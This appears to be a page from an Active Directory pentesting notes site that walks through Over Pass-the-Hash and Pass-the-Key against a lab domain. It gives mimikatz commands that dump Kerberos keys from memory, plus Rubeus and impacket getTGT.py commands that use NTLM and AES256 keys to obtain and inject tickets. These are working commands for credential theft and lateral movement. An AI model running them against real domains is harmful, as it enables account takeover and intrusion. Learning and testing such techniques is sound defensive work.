---
description: >-
  Active Directory security notes for Over Pass-the-Hash / Pass-the-Key, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Over Pass-the-Hash / Pass-the-Key

Kerberos supports several key types, including `RC4`, `AES128`, and `AES256`.

With `mimikatz`, the following command opens a new session and also modifies the Kerberos context in memory.

```bash
.\mimikatz.exe

sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3312).png" alt=""><figcaption></figcaption></figure>

Once this context is loaded, we can request a TGT with `Rubeus`.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /rc4:a87f3a337d73085c45f9416be5787d86 /ptt
```

This command retrieves the TGT of the account and injects it directly into memory.

<figure><img src="../../.gitbook/assets/{A29AAC3A-D054-4A2F-B395-DA99718358DD}.png" alt=""><figcaption></figcaption></figure>

To see the Kerberos keys present in memory for an account, we can use `sekurlsa::ekeys`.

```bash
.\mimikatz.exe

sekurlsa::ekeys
```

We then recover several representations of the same key, for example in `RC4` and in `AES256`.

<figure><img src="../../.gitbook/assets/{2823A2EE-D1F2-42D4-A7E4-16FA91679A6C}.png" alt=""><figcaption></figcaption></figure>

We can then request a TGT with the AES key.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /aes256:ed4d2f076e72933e67f5da9e4f4e5f21da0ba8d491a20b40b4aaa377dc81d5b5 /ptt
```

Under Linux, the same operation can be done with `getTGT.py`.

```bash
getTGT.py whoami.local/administrador -hashes :a87f3a337d73085c45f9416be5787d86 
```

<figure><img src="../../.gitbook/assets/{1157132A-AF5A-44C1-957C-0B5C7D660AE6}.png" alt=""><figcaption></figcaption></figure>
